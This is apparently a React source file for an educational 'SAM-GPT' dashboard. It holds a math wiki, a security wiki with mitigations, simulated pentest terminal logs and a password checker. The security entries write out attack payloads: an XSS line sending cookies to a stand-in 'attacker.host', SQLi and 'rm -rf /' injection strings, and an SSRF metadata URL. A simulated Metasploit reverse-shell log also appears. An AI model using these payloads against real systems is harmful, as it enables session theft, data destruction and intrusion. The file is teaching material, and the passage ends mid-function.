import React, { useState } from "react";
import BiologyPortal from "./BiologyPortal";
import PhysicsPortal from "./PhysicsPortal";
import ChemistryPortal from "./ChemistryPortal";
import MathematicsPortal from "./MathematicsPortal";
import ComputerSciencePortal from "./ComputerSciencePortal";
import {
  Download,
  Newspaper,
  TrendingUp,
  Image as ImageIcon,
  Database,
  ArrowRight,
  TrendingDown,
  Check,
  Building,
  Calendar,
  Sparkles,
  RefreshCw,
  Shield,
  Terminal,
  Lock,
  Unlock,
  Search,
  Bug,
  Fingerprint,
  AlertTriangle,
  Cpu,
  Layers,
  Eye,
  BookOpen,
  Binary,
  Calculator,
  Bot,
  Sliders,
  Settings,
  Info,
  CheckCircle,
  Copy,
} from "lucide-react";
import {
  ResponsiveContainer,
  BarChart,
  Bar,
  LineChart,
  Line,
  AreaChart,
  Area,
  XAxis,
  YAxis,
  CartesianGrid,
  Tooltip,
  Legend,
} from "recharts";
import { AnalysisResult, NewsItem } from "../types";

export interface MathWikiItem {
  category: "algebra" | "data_logarithms" | "datascience" | "datastructures";
  title: string;
  conceptName: string;
  formula?: string;
  description: string;
  application: string;
  complexity?: string;
}

const MATH_WIKI_ITEMS: MathWikiItem[] = [
  {
    category: "algebra",
    title: "Systems of Linear Equations (Matrix Rank)",
    conceptName: "Linear System Matrix Solver",
    formula: "A x = b",
    description: "A collection of multiple linear equations sharing identical variables. They are solved through Gaussian Elimination, Cramer's determinant rule, or matrix inversion calculations.",
    application: "Supply chain network flux modeling, structural engineering stress analyses, and computer graphics vector transform rendering screens."
  },
  {
    category: "algebra",
    title: "Logarithmic Change of Base Rule",
    conceptName: "Change of Base Theorem",
    formula: "log_b(x) = log_k(x) / log_k(b)",
    description: "Enables calculating logarithms of any experimental base by utilizing a standard common natural logarithm (ln) or standard base-10 systems built natively into host hardware.",
    application: "Signal modulation calculations, decibel sound pressure scales, and algorithmic depth analyses."
  },
  {
    category: "algebra",
    title: "Quadratic Formula & Root Determinants",
    conceptName: "Parabolic Root Resolver",
    formula: "x = (-b ± √(b² - 4ac)) / 2a",
    description: "Solves standard second-degree polynomial curves, checking root behaviors using the discriminant (D = b² - 4ac) for distinct real, single repeated, or complex imaginary roots.",
    application: "Trajectory computations, physical projectile mechanics, optimization thresholds, and parabolic design shapes."
  },
  {
    category: "data_logarithms",
    title: "Information Theory Entropy (Shannon Entropy)",
    conceptName: "Shannon Information Entropy Measure",
    formula: "H(X) = - Σ [ P(x_i) * log_2(P(x_i)) ]",
    description: "Quantifies the mathematical average rate at which information is emitted by a stochastic source. Leverages logarithmic units (bits) to express system uncertainty.",
    application: "Data compression algorithms (Huffman tree modeling), telecommunication bandwidth limits, and machine learning decision tree split optimization."
  },
  {
    category: "data_logarithms",
    title: "Maximum Likelihood & Log-Likelihood Estimation",
    conceptName: "Log-Likelihood Estimator",
    formula: "ln(L(θ)) = Σ ln(f(x_i | θ))",
    description: "Inverts continuous probability products into simple additive linear summations via natural logarithms (ln). This facilitates optimal derivative evaluations during numerical optimization.",
    application: "Calibrating logistic model parameters, computing Gaussian mixture fittings, and processing Bayesian classifiers."
  },
  {
    category: "datascience",
    title: "Gradient Descent Optimization",
    conceptName: "First-order Iterative Cost Minimizer",
    formula: "θ_new = θ - α * ∇J(θ)",
    description: "An optimization algorithm used to minimize model loss functions by iteratively tracking the inverse direction of steepest cost gradients.",
    application: "Deep neural network weight backpropagation training loops, training support vector models, and logistic classification mappings."
  },
  {
    category: "datascience",
    title: "Principal Component Analysis (PCA)",
    conceptName: "Eigenvalue Dimension Minimization",
    formula: "Cov(X) * v = λ * v",
    description: "An unsupervised dimension reductions methodology that maps covariance eigenvectors to identify principal coordinates tracking high variance trends.",
    application: "Facial feature landmark grouping, genomic DNA code profiling, and preprocessing extremely wide dataset variables."
  },
  {
    category: "datascience",
    title: "Line of Regression (Ordinary Least Squares)",
    conceptName: "Bivariate Trend Fitter",
    formula: "y = m * x + c",
    description: "Fits a straight relational trend line to a grid of data coordinate plots, minimizing the sum of squared differences (O.L.S. errors) between observed values and estimates.",
    application: "Forecasting market indicators, physical load-bearing estimates, and statistical trend analytics."
  },
  {
    category: "datastructures",
    title: "Binary Search Tree (BST)",
    conceptName: "Hierarchical Node-Splitting Tree",
    formula: "Height: O(log N) Average | O(N) Worst-Case",
    description: "A binary node structure where every branching point preserves the BST relationship: left children values are strictly smaller than root, and right values are larger.",
    application: "Constructing relational databases indexes (such as B-Trees), path dictionaries, and dynamic key sorting registers.",
    complexity: "Search: O(log N) | Insert: O(log N) | Space: O(N)"
  },
  {
    category: "datastructures",
    title: "Graph Structures (Adjacency Matrix/List)",
    conceptName: "Entity Vertex Relational Edge Grid",
    formula: "Space Complexity: O(V + E) for Lists | O(V²) for Matrices",
    description: "A structural diagram modeling entities (vertices) linked together by relationships (edges). Models directed/undirected, or weighted networks.",
    application: "GPS route coordinates navigation (Dijkstra / A*), peer network connections, and database transaction lock analysis.",
    complexity: "Breadth-First / Depth-First traversal: O(V + E)"
  },
  {
    category: "datastructures",
    title: "Hash Tables & Collisions",
    conceptName: "Constant Time Key-Value Registry",
    formula: "Search Complexity: O(1) Constant Time",
    description: "Translates keys into indices using modular algebraic hashing routines, utilizing linked-lists or open addressing to resolve collisions when key hashes overlap.",
    application: "RAM-speed cache registers, cryptographic state validation, dictionary indices, and blockchain nodes.",
    complexity: "Search: O(1) average, O(N) degenerate | Space: O(N)"
  }
];

export interface WikiItem {
  category: "vulnerabilities" | "methodologies" | "tools" | "defenders";
  title: string;
  severity: "CRITICAL" | "HIGH" | "MEDIUM" | "LOW" | "INFO" | "TOOL" | "DEFENSE";
  description: string;
  penetrationMethod: string;
  mitigation: string;
}

const WIKI_ITEMS: WikiItem[] = [
  {
    category: "vulnerabilities",
    title: "SQL Injection (SQLi) - OWASP A03",
    severity: "CRITICAL",
    description: "Occurs when untrusted user input is directly concatenated into database SQL queries without parameterized validation, allowing attackers to manipulate queries, bypass logins, and read, dump, or overwrite database tables.",
    penetrationMethod: "Testing URL/form parameters with quotes (') or payloads like ' OR '1'='1. Extracting records via UNION-select statements.",
    mitigation: "Strictly utilize prepared statements with parameter binding (parameterized queries) in database ORMs or libraries."
  },
  {
    category: "vulnerabilities",
    title: "Cross-Site Scripting (XSS) - OWASP A03",
    severity: "HIGH",
    description: "Allows attackers to inject malicious executable JavaScript payloads into trusted client-side websites, which run inside the innocent user's browser, stealing cookies, session tokens, or taking over active portal DOM actions.",
    penetrationMethod: "Injecting scripts <script>fetch('attacker.host/log?doc='+document.cookie)</script> in user comment forms or search query parameters.",
    mitigation: "Execute intensive escaping/encoding on outputs, sanitize raw HTML with dynamic purifiers, and deploy persistent Content Security Policies (CSP)."
  },
  {
    category: "vulnerabilities",
    title: "Server-Side Request Forgery (SSRF) - OWASP A10",
    severity: "HIGH",
    description: "Allows a remote attacker to abuse web application server parameters to initiate HTTP/TCP requests to secondary internal backend servers (like administration routing gates, cloud-credentials metadata endpoints, or database arrays) that the server has direct LAN network connectivity accessing.",
    penetrationMethod: "Supplying internal standard addresses (e.g., http://169.254.169.254/latest/meta-data/ or http://localhost:8080/admin) into file upload paths or integration webhooks.",
    mitigation: "Deploy strict application-layer allowlists for URL inputs, isolate backend subnets via Firewalls/VPCs, and reject direct metadata requests."
  },
  {
    category: "vulnerabilities",
    title: "Broken Object Level Authorization (BOLA)",
    severity: "HIGH",
    description: "Commonly referred to as IDOR. Occurs when an API endpoint exposes database identifiers directly without validating if the currently logged-in account has corresponding access rights.",
    penetrationMethod: "Iterating UUID/integer values in API routes, such as swapping /api/v1/invoice/1001 to /api/v1/invoice/1002.",
    mitigation: "Establish granular object-level authorization policies checking session tokens against ownership matrices for every database query."
  },
  {
    category: "vulnerabilities",
    title: "Command Injection",
    severity: "CRITICAL",
    description: "Occurs when user-supplied parameters are directly evaluated inside raw Linux/Windows shell executing processes, allowing remote shell control.",
    penetrationMethod: "Adding shell separators (e.g., ; rm -rf / or && whoami) to parameter fields evaluating utility tasks like network pingers.",
    mitigation: "Strictly isolate shell operations, prefer language-native SDK hooks, or process input arguments exclusively using hard validation white-lists."
  },
  {
    category: "methodologies",
    title: "Information Gathering & Passive OSINT",
    severity: "INFO",
    description: "The reconnaissance phase where penetration testers gather public server records, DNS profiles, active subdomains, WHOIS certificates, exposed source files, and employee network handles without making direct disruptive network queries.",
    penetrationMethod: "Leveraging WHOIS databases, searching Shodan, performing Google Dork queries (site:target.com filetype:cfg), and inspecting DNS TXT and SPF fields.",
    mitigation: "Routinely audit publicly shared infrastructure data, purge leftover debug configuration files from web roofs, and secure directory indices."
  },
  {
    category: "methodologies",
    title: "Active Scanning & Fingerprinting",
    severity: "INFO",
    description: "Actively scanning host ports, querying accessible protocol systems, identifying OS names/builds, and mapping active services to construct a complete map of network nodes.",
    penetrationMethod: "Executing port sweeps, TCP SYN half-open scans, service banners grabs, and OS heuristic analysis to match software version databases.",
    mitigation: "Deploy automated Intrusion Prevention Systems (IPS), configure firewalls to block unsolicited sweeps, and disable banners in server configurations."
  },
  {
    category: "methodologies",
    title: "Exploitation (Gaining Access)",
    severity: "INFO",
    description: "Executing precise exploit payloads against identified service vulnerabilities to establish initial active control, reverse shells, or admin logins.",
    penetrationMethod: "Utilizing public CVE software payloads or crafting customized requests to trigger code paths leading to memory errors.",
    mitigation: "Patch servers instantly, secure configurations according to CIS benchmarks, and disable unused remote legacy protocols."
  },
  {
    category: "methodologies",
    title: "Privilege Escalation",
    severity: "INFO",
    description: "Progressing from a low-privilege system account (e.g., Web User/demonz) to root or system-administrative control inside the compromised host.",
    penetrationMethod: "Exploiting misconfigured SUID binaries, kernel race conditions, exposed cleartext password keys in config files, or loose sudoers privileges.",
    mitigation: "Configure strict Principle of Least Privilege policies, audit filesystem write permissions on standard directories, and run rootless system processes."
  },
  {
    category: "tools",
    title: "Nmap (Network Mapper)",
    severity: "TOOL",
    description: "The gold-standard open-source network utility for host discovery, port scanning, service banner detection, and vulnerability audit scripting.",
    penetrationMethod: "Using custom scripts (nmap --script vulns) to pinpoint known CVEs on running application ports dynamically.",
    mitigation: "Configure intrusion detection systems to trigger alerts when rapid TCP SYN sweeps or port scans hit active firewalls."
  },
  {
    category: "tools",
    title: "Burp Suite Proxy",
    severity: "TOOL",
    description: "An advanced interactive Web Proxy system designed specifically to intercept, reorder, fuzz, and repeat raw HTTP requests going from browsers to server APIs.",
    penetrationMethod: "Configuring a local browser proxy, modifying query headers, cookies, and JSON arguments mid-transit, and fuzzing backend endpoints.",
    mitigation: "Enforce digital JSON Web Token signatures, secure cookies with HttpOnly, Secure, SameSite attributes, and enforce structural schema validations."
  },
  {
    category: "tools",
    title: "Metasploit Framework",
    severity: "TOOL",
    description: "A comprehensive modular exploitation framework comprising thousands of publicly audited payloads, shellcode utilities, and listener servers.",
    penetrationMethod: "Selecting a verified exploit module matching a target host version (e.g., SMB/EternalBlue) and executing a listener command.",
    mitigation: "Maintain strict software patch levels, deactivate unneeded legacy protocols, and deploy host-level endpoint detection (EDR) software."
  },
  {
    category: "tools",
    title: "John the Ripper / Hashcat",
    severity: "TOOL",
    description: "Highly optimized password cracking platforms that consume wordlists and rules to execute GPU-accelerated brute force audits on stolen password hashes.",
    penetrationMethod: "Performing dictionary attacks, hybrid prefix/suffix additions, and rainbow table queries against raw bcrypt, SHA-256, or MD5 strings.",
    mitigation: "Store passwords exclusively using highly iterative slow-hashing algorithms like Argon2id or bcrypt with high work factors."
  },
  {
    category: "defenders",
    title: "Zero Trust Network Architecture",
    severity: "DEFENSE",
    description: "A strict posture guideline specifying that no user, device, or network hub is assumed secure by default, demanding continuous micro-segmentation, verification, and end-to-end encryption at all paths.",
    penetrationMethod: "Even with physical LAN jack access, an unauthorized asset is blocked from viewing local subnets or database registries without MFA keys.",
    mitigation: "Establish microservice authentication policies, continuous posture checks, and strictly managed single sign-on IAM pipelines."
  },
  {
    category: "defenders",
    title: "Advanced End-to-End Cryptography",
    severity: "DEFENSE",
    description: "Employing mathematical security architectures (AES-256 for symmetric data blocks, RSA/ECC for asymmetric handshakes, SHA-2/SHA-3 for state hashes) to safeguard data at rest and data in transit.",
    penetrationMethod: "Preventing wiretapping or man-in-the-middle attacks on open Wi-Fi nodes from reading packet payloads.",
    mitigation: "Use TLS 1.3, configure strict PFS (Perfect Forward Secrecy) cipher suites, and keep cryptographic key libraries highly secure."
  },
  {
    category: "defenders",
    title: "Web Application Firewalls (WAF)",
    severity: "DEFENSE",
    description: "A specialized security gateway that inspects HTTP/HTTPS traffic to block injection attacks, malicious user-agents, automated scraping, and DDoS behaviors.",
    penetrationMethod: "Denies standard exploitation patterns before they reach frontends.",
    mitigation: "Deploy managed cloud-layer rulesets (e.g. Cloudflare, AWS WAF API rules) with customized rates, geoblocking, and signature inspectors."
  }
];

interface PreviewWorkspaceProps {
  currentImageUrl: string | null;
  currentImagePrompt: string | null;
  currentAnalysis: AnalysisResult | null;
  newsItems: NewsItem[];
  loadingNews: boolean;
  onRefreshNews: () => void;
  activeWorkTab: "image" | "news" | "hacking" | "math" | "assistant";
  setActiveWorkTab: (tab: "image" | "news" | "hacking" | "math" | "assistant") => void;
}

export default function PreviewWorkspace({
  currentImageUrl,
  currentImagePrompt,
  currentAnalysis,
  newsItems,
  loadingNews,
  onRefreshNews,
  activeWorkTab,
  setActiveWorkTab,
}: PreviewWorkspaceProps) {
  const [downloading, setDownloading] = useState(false);

  // States for Cybersecurity and Ethical Hacking Hub
  const [hackingCategory, setHackingCategory] = useState<"vulnerabilities" | "methodologies" | "tools" | "defenders">("vulnerabilities");
  const [wikiSearch, setWikiSearch] = useState("");
  const [simCommand, setSimCommand] = useState("nmap");
  const [simRunning, setSimRunning] = useState(false);
  const [simTerminal, setSimTerminal] = useState<string[]>([
    "SAM-GPT Cybersecurity Shell v4.95",
    "Select a command from the utility bar and trigger security scan audit..."
  ]);
  const [passwordInput, setPasswordInput] = useState("");
  const [passwordVerdict, setPasswordVerdict] = useState<{
    score: number;
    verdict: string;
    crackedTime: string;
    suggestion: string;
  } | null>(null);

  // States for AI Assistant Information Hub & Controller
  const [paramTemperature, setParamTemperature] = useState(0.7);
  const [paramMaxTokens, setParamMaxTokens] = useState(2048);
  const [paramGrounding, setParamGrounding] = useState(true);
  const [paramModelType, setParamModelType] = useState<"gemini-2.5-flash" | "gemini-2.5-pro" | "experimental">("gemini-2.5-flash");
  const [selectedPersonaId, setSelectedPersonaId] = useState<"general" | "coder" | "hacking" | "math" | "writer">("general");
  const [copiedQueryId, setCopiedQueryId] = useState<number | null>(null);
  const [assistantKnowledgeSearch, setAssistantKnowledgeSearch] = useState("");
  const [knowledgeCategoryFilter, setKnowledgeCategoryFilter] = useState<"all" | "tech" | "space_science" | "humanities_history" | "art_cognitive" | "biology">("all");
  const [activeBiologyTopic, setActiveBiologyTopic] = useState<"cell" | "genetics" | "physiology" | "plants" | "ecology" | "evolution">("cell");
  const [copiedBiologyPromptId, setCopiedBiologyPromptId] = useState<string | null>(null);
  const [voicePlaybackSpeed, setVoicePlaybackSpeed] = useState(1.0);

  const [activeHost, setActiveHost] = useState("api-endpoint.firm.local");
  const [hostStatus, setHostStatus] = useState<"vulnerable" | "patched">("vulnerable");
  const [scanningActive, setScanningActive] = useState(false);
  const [scanOutput, setScanOutput] = useState<string[]>([
    "[SECOPS-LAB] > Ready. Select target environment and run posture audit."
  ]);
  const [securityScanned, setSecurityScanned] = useState(false);
  const [securityPatched, setSecurityPatched] = useState(false);

  // States for Mathematics, Algebra, Data Science and Data Structures Hub
  const [mathSubCategory, setMathSubCategory] = useState<"algebra" | "data_logarithms" | "datascience" | "datastructures">("algebra");
  const [mathWikiSearch, setMathWikiSearch] = useState("");
  
  // Algebra Logarithm state parameters
  const [algebraNum, setAlgebraNum] = useState<number>(32);
  const [algebraBase, setAlgebraBase] = useState<number>(2);
  
  // Quadratic solver elements
  const [quadA, setQuadA] = useState<number>(1);
  const [quadB, setQuadB] = useState<number>(-5);
  const [quadC, setQuadC] = useState<number>(6);

  // Data Science regression simulations model parameters
  const [dsSlope, setDsSlope] = useState<number>(1.5);
  const [dsIntercept, setDsIntercept] = useState<number>(3);
  const [dsNoise, setDsNoise] = useState<number>(1.2);
  const [dsRegMethod, setDsRegMethod] = useState<"linear" | "logarithmic" | "exponential">("linear");

  // Data Structures Visualizer: Heap / Stack / Queue representation
  const [dsStructType, setDsStructType] = useState<"stack" | "queue" | "bst">("stack");
  const [dsMemInput, setDsMemInput] = useState<string>("");
  const [dsMemArray, setDsMemArray] = useState<string[]>(["Core_Header", "Token_Buffer", "Task_Node"]);

  // Solve Logarithm dynamically
  const solveLogarithm = () => {
    if (algebraNum <= 0) return { error: "Value must be strictly positive (> 0)" };
    if (algebraBase <= 0) return { error: "Base must be strictly positive (> 0)" };
    if (algebraBase === 1) return { error: "Base cannot equal 1" };
    const result = Math.log(algebraNum) / Math.log(algebraBase);
    return {
      success: true,
      result: Number(result.toFixed(5)),
      explanation: `log_${algebraBase}(${algebraNum}) = ${result.toFixed(5)} because ${algebraBase}^${result.toFixed(2)} ≈ ${algebraNum}`
    };
  };

  // Solve Quadratic formula dynamically
  const solveQuadratic = () => {
    if (quadA === 0) {
      if (quadB === 0) {
        return { type: "invalid", root1: "None", root2: "None", explanation: "a and b are both 0. Cannot compute roots." };
      }
      return { type: "linear", root1: -quadC / quadB, explanation: "a is 0, resolving as a standard linear model: x = -c/b" };
    }
    const d = quadB * quadB - 4 * quadA * quadC;
    if (d > 0) {
      const root1 = (-quadB + Math.sqrt(d)) / (2 * quadA);
      const root2 = (-quadB - Math.sqrt(d)) / (2 * quadA);
      return {
        type: "real_distinct",
        d,
        root1: Number(root1.toFixed(5)),
        root2: Number(root2.toFixed(5)),
        explanation: `Discriminant D > 0 (${d.toFixed(2)}). Solves with two distinct real roots.`
      };
    } else if (d === 0) {
      const root = -quadB / (2 * quadA);
      return {
        type: "real_repeated",
        d,
        root1: Number(root.toFixed(5)),
        root2: Number(root.toFixed(5)),
        explanation: `Discriminant D = 0. Solves with one repeated real root.`
      };
    } else {
      const realPart = -quadB / (2 * quadA);
      const imagPart = Math.sqrt(-d) / (2 * quadA);
      return {
        type: "complex",
        d,
        root1: `${realPart.toFixed(4)} + ${imagPart.toFixed(4)}i`,
        root2: `${realPart.toFixed(4)} - ${imagPart.toFixed(4)}i`,
        explanation: `Discriminant D < 0 (${d.toFixed(2)}). Solves with conjugate complex roots.`
      };
    }
  };

  // Generate dynamic regression chart dataset
  const getRegressionDataset = () => {
    const list = [];
    for (let x = 1; x <= 12; x++) {
      let yPure = 0;
      if (dsRegMethod === "linear") {
        yPure = dsSlope * x + dsIntercept;
      } else if (dsRegMethod === "logarithmic") {
        yPure = dsSlope * Math.log(x) + dsIntercept;
      } else if (dsRegMethod === "exponential") {
        yPure = dsIntercept * Math.exp(0.12 * dsSlope * x);
      }
      
      const noiseTerm = Math.sin(x * 12.5) * dsNoise;
      const yObserved = yPure + noiseTerm;
      
      list.push({
        x: x,
        "Observed (Scatter)": Number(yObserved.toFixed(2)),
        "Regression Trend (Ideal)": Number(yPure.toFixed(2)),
      });
    }
    return list;
  };

  const handleRunSimCommand = (cmd: string) => {
    if (simRunning) return;
    setSimRunning(true);
    setSimCommand(cmd);
    setSimTerminal(["SEC_SHELL > Initializing module: " + cmd.toUpperCase() + "...", "SEC_SHELL > Connecting sandbox session layer..."]);
    
    const logsMap: Record<string, string[]> = {
      nmap: [
        "SEC_SHELL > Discoverable scanning hosts under network segment: 10.0.45.0/24...",
        "SEC_SHELL > [SCAN] Testing active connection ping routes...",
        "SEC_SHELL > host: 10.0.45.12 (target-server.local) is UP. Low network latency.",
        "SEC_SHELL > scanning 1000 common internet service TCP/UDP port listeners...",
        "SEC_SHELL > [REPORT] Analysis completed successfully.",
        "SEC_SHELL > PORT     STATE    SERVICE       SOFTWARE VERSION",
        "SEC_SHELL > 22/tcp   open     ssh           OpenSSH 7.4 (CVE-2018-15473)",
        "SEC_SHELL > 80/tcp   open     http          Apache httpd 2.4.25 (Vuln: Outdated)",
        "SEC_SHELL > 443/tcp  open     https         Apache httpd 2.4.25 (TLS 1.1 Enabled)",
        "SEC_SHELL > 3306/tcp open     mysql         MySQL 5.5.54 (Unencrypted bindings)",
        "SEC_SHELL > -------------------------------------------------------------",
        "SEC_SHELL > Audit target summary: 4 warning levels flagged. Please review mitigation paths."
      ],
      sqlmap: [
        "SEC_SHELL > sqlmap/1.5.12 - automated SQL Injection checking engine active.",
        "SEC_SHELL > [INFO] testing target URL: http://target-server.local/store.php?category=9",
        "SEC_SHELL > [INFO] checking parameter parameter: 'category' ...",
        "SEC_SHELL > [INFO] testing injection heuristics: [UNION query, Boolean-based, Stacked queries]",
        "SEC_SHELL > [CRITICAL] GET parameter 'category' is vulnerability-prone!",
        "SEC_SHELL > Back-End DBMS detected: PostgreSQL >= 9.6",
        "SEC_SHELL > [SCHEMA] exposed table grids: ['public.users', 'public.orders', 'admin_creds']",
        "SEC_SHELL > dumping user keys count: 12 admin hashes found.",
        "SEC_SHELL > SECURITY NOTICE: Stop database raw concatenation. Re-author code using parameterized bindings."
      ],
      hydra: [
        "SEC_SHELL > hydra v9.2 - multi-threaded protocol login cracker.",
        "SEC_SHELL > target host: ssh://10.0.45.12:22 - targeting service: SSH",
        "SEC_SHELL > loaded user indices: ['admin', 'root', 'user1', 'secops'] (4 loaded)",
        "SEC_SHELL > loaded dictionary path: rockyou_100.txt (100 popular keywords)",
        "SEC_SHELL > launching brute-force threads (16 concurrent child pipes)...",
        "SEC_SHELL > [ATTEMPT] ssh://admin:password -> failed (401)",
        "SEC_SHELL > [ATTEMPT] ssh://root:root123 -> failed (401)",
        "SEC_SHELL > [ATTEMPT] ssh://admin:qwerty -> failed (401)",
        "SEC_SHELL > [ATTEMPT] ssh://admin:admin123 -> failed (401)",
        "SEC_SHELL > [SUCCESS] cracked login found! [ssh] target: 10.0.45.12 - user: admin - pass: shadow99",
        "SEC_SHELL > RECOMMENDATION: Enforce certificate-based SSH authentication; block simple credential log-ins."
      ],
      metasploit: [
        "SEC_SHELL > msfconsole v6.1.4 - elite penetration suite ready.",
        "SEC_SHELL > msf > use exploit/multi/http/apache_mod_cgi_bash_env_exec",
        "SEC_SHELL > msf exploit(...) > set RHOSTS 10.0.45.12",
        "SEC_SHELL > msf exploit(...) > set LHOST 10.0.45.5",
        "SEC_SHELL > msf exploit(...) > set PAYLOAD linux/x64/shell/reverse_tcp",
        "SEC_SHELL > msf exploit(...) > check - vulnerability probe running...",
        "SEC_SHELL > [PROBE] Target is vulnerable to Shellshock CVE-2014-6271.",
        "SEC_SHELL > msf exploit(...) > run - dispatching payload pipeline...",
        "SEC_SHELL > [SUCCESS] Command shell session 1 opened (10.0.45.5:4444 -> 10.0.45.12:38421)...",
        "SEC_SHELL > $ whoami -> 'apache-www'",
        "SEC_SHELL > $ cat /etc/passwd -> [extracted passwd fields]",
        "SEC_SHELL > Closed active session 1. Sandbox simulation complete."
      ]
    };

    const targetLogs = logsMap[cmd] || ["Invalid command module loaded."];
    let index = 0;
    const interval = setInterval(() => {
      if (index < targetLogs.length) {
        setSimTerminal(prev => [...prev, targetLogs[index]]);
        index++;
      } else {
        clearInterval(interval);
        setSimRunning(false);
      }
    }, 200);
  };

  const handleTestPassword = (pass: string) => {
    setPasswordInput(pass);
    if (!pass) {
      setPasswordVerdict(null);
      return;
    }
    let score = 0;
    let suggestions: string[] = [];
    if (pass.length >= 8) score += 1;
    if (pass.length >= 12) score += 1;
    if (/[A-Z]/.test(pass) && /[a-z]/.test(pass)) score += 1;
    if (/[0-9]/.test(pass)) score += 1;
    if (/[^A-Za-z0-9]/.test(pass)) score += 1;

    let verdict = "WEAK";
    let crackedTime = "Instant (Milliseconds)";
    if (score === 5) {
      verdict = "MILITARY-GRADE SECURITY";
      crackedTime = "Approx. 400 Trillion Years (Using quantum clusters)";
    } else if (score === 4) {
      verdict = "STRONG ACCESS DEFENSE";
      crackedTime = "Approx. 800 Years";
    } else if (score === 3) {
      verdict = "MODERATE DEFENSE";
      crackedTime = "Approx. 12 Days";
    } else if (score === 2) {
      verdict = "VULNERABLE PASS";
      crackedTime = "Approx. 4 Minutes";
    }

    if (pass.length < 8) suggestions.push("Extend character length past 8 (prefer 14+ characters)");
    if (!/[A-Z]/.test(pass)) suggestions.push("Incorporate upper-case letters");
    if (!/[a-z]/.test(pass)) suggestions.push("Incorporate lower-case letters");
    if (!/[0-9]/.test(pass)) suggestions.push("Add numerical digits");
    if (!/[^A-Za-z0-9]/.test(pass)) suggestions.push("Use specialist non-alphanumeric punctuation (e.g. $, !, @)");

    setPasswordVerdict({
      score,
      verdict,
      crackedTime,
      suggestion: suggestions.length > 0 ? suggestions[0] : "Complies perfectly with CIS password security parameters."
    });
  };

  const runVulnerabilityScan = () => {
    if (scanningActive) return;
    setScanningActive(true);
    setScanOutput(["[SECOPS-LAB] > Initiating posture scan on host: " + activeHost + "...", "[SECOPS-LAB] > Querying ports, firewalls, HTTP headers, CORS..."]);
    
    const steps = [
      "[SECOPS-LAB] > DNS records mapping active paths... OK",
      hostStatus === "vulnerable" 
        ? "[SECOPS-LAB] > [CRITICAL ALERT] Found unparameterized database connection routes!" 
        : "[SECOPS-LAB] > [SECURE] DB query connections configured with prepared statements.",
      hostStatus === "vulnerable"
        ? "[SECOPS-LAB] > [WARNING] Broad CORS configuration found: Access-Control-Allow-Origin: *"
        : "[SECOPS-LAB] > [SECURE] CORS policies restricted to strict subdomains.",
      hostStatus === "vulnerable"
        ? "[SECOPS-LAB] > [WARNING] Security HTTP headers missing: X-Frame-Options, Content-Security-Policy (CSP)"
        : "[SECOPS-LAB] > [SECURE] Advanced security headers injected properly.",
      hostStatus === "vulnerable"
        ? "[SECOPS-LAB] > Result: Vulnerable node! Exposed to SQLi and Clickjacking."
        : "[SECOPS-LAB] > Result: Fully hardened corporate assets."
    ];

    let i = 0;
    const interval = setInterval(() => {
      if (i < steps.length) {
        setScanOutput(prev => [...prev, steps[i]]);
        i++;
      } else {
        clearInterval(interval);
        setScanningActive(false);
        setSecurityScanned(true);
      }
    }, 250);
  };

  const applySecurityPatches = () => {
    setScanningActive(true);
    setScanOutput(["[SECOPS-LAB] > Deploying dynamic firewalls...", "[SECOPS-LAB] > Hardening configurations...", "[SECOPS-LAB] > Refactoring query parameters...", "[SECOPS-LAB] > Activating Web Application Firewall (WAF)..."]);
    
    setTimeout(() => {
      setHostStatus("patched");
      setSecurityPatched(true);
      setScanOutput(prev => [
        ...prev,
        "[SECOPS-LAB] > [PATCH SUCCESSFUL] Server has transitioned to HARDENED environment state.",
        "[SECOPS-LAB] > DB parameter controls applied.",
        "[SECOPS-LAB] > CORS strictly re-calibrated.",
        "[SECOPS-LAB] > CSP header policies deployed.",
        "[SECOPS-LAB] > Web Application Firewall (WAF) routing finalized."
      ]);
      setScanningActive(false);
    }, 1000);
  };

  // Trigger browser download for base64 generated images
  const handleDownloadImage = () => {
    if (!currentImageUrl) return;
    setDownloading(true);
    try {
      const link = document.createElement("a");
      link.href = currentImageUrl;
      link.download = `sam-gpt-generative-${Date.now()}.png`;
      document.body.appendChild(link);
      link.click();
      document.body.removeChild(link);
    } catch (e) {
      console.error("Download failed:", e);
    } finally {
      setTimeout(() => setDownloading(false), 800);
    }
  };

  // Safe chart drawing using dynamic configurations and custom themes
  const renderChart = (config: any) => {
    if (!config || !config.data || config.data.length === 0) {
      return (
        <div className="flex h-48 items-center justify-center rounded-xl bg-slate-900/40 border border-slate-800 text-xs text-slate-500">
          No graphical metrics were returned for this file.
        </div>
      );
    }

    const { chartType, xAxisKey, dataKeys, data } = config;

    if (chartType === "line") {
      return (
        <LineChart data={data}>
          <CartesianGrid strokeDasharray="3 3" stroke="#1e293b" opacity={0.4} />
          <XAxis dataKey={xAxisKey} stroke="#64748b" fontSize={11} tickLine={false} />
          <YAxis stroke="#64748b" fontSize={11} tickLine={false} />
          <Tooltip
            contentStyle={{ backgroundColor: "#020617", border: "1px solid #1e293b", borderRadius: "10px" }}
            labelClassName="text-slate-400 font-medium"
          />
          <Legend wrapperStyle={{ fontSize: 11, color: "#94a3b8" }} />
          {dataKeys.map((key: string, idx: number) => (
            <Line
              key={key}
              type="monotone"
              dataKey={key}
              stroke={idx === 0 ? "#22d3ee" : "#3b82f6"}
              strokeWidth={2}
              activeDot={{ r: 6 }}
            />
          ))}
        </LineChart>
      );
    }

    if (chartType === "area") {
      return (
        <AreaChart data={data}>
          <CartesianGrid strokeDasharray="3 3" stroke="#1e293b" opacity={0.4} />
          <XAxis dataKey={xAxisKey} stroke="#64748b" fontSize={11} tickLine={false} />
          <YAxis stroke="#64748b" fontSize={11} tickLine={false} />
          <Tooltip
            contentStyle={{ backgroundColor: "#020617", border: "1px solid #1e293b", borderRadius: "10px" }}
            labelClassName="text-slate-400 font-medium"
          />
          <Legend wrapperStyle={{ fontSize: 11, color: "#94a3b8" }} />
          {dataKeys.map((key: string, idx: number) => (
            <Area
              key={key}
              type="monotone"
              dataKey={key}
              stroke={idx === 0 ? "#06b6d4" : "#2563eb"}
              fill={idx === 0 ? "rgba(6,182,212,0.15)" : "rgba(37,99,235,0.15)"}
              strokeWidth={2}
            />
          ))}
        </AreaChart>
      );
    }

    // Default: Bar Chart
    return (
      <BarChart data={data}>
        <CartesianGrid strokeDasharray="3 3" stroke="#1e293b" opacity={0.4} />
        <XAxis dataKey={xAxisKey} stroke="#64748b" fontSize={11} tickLine={false} />
        <YAxis stroke="#64748b" fontSize={11} tickLine={false} />
        <Tooltip
          contentStyle={{ backgroundColor: "#020617", border: "1px solid #1e293b", borderRadius: "10px" }}
          labelClassName="text-slate-400 font-medium"
        />
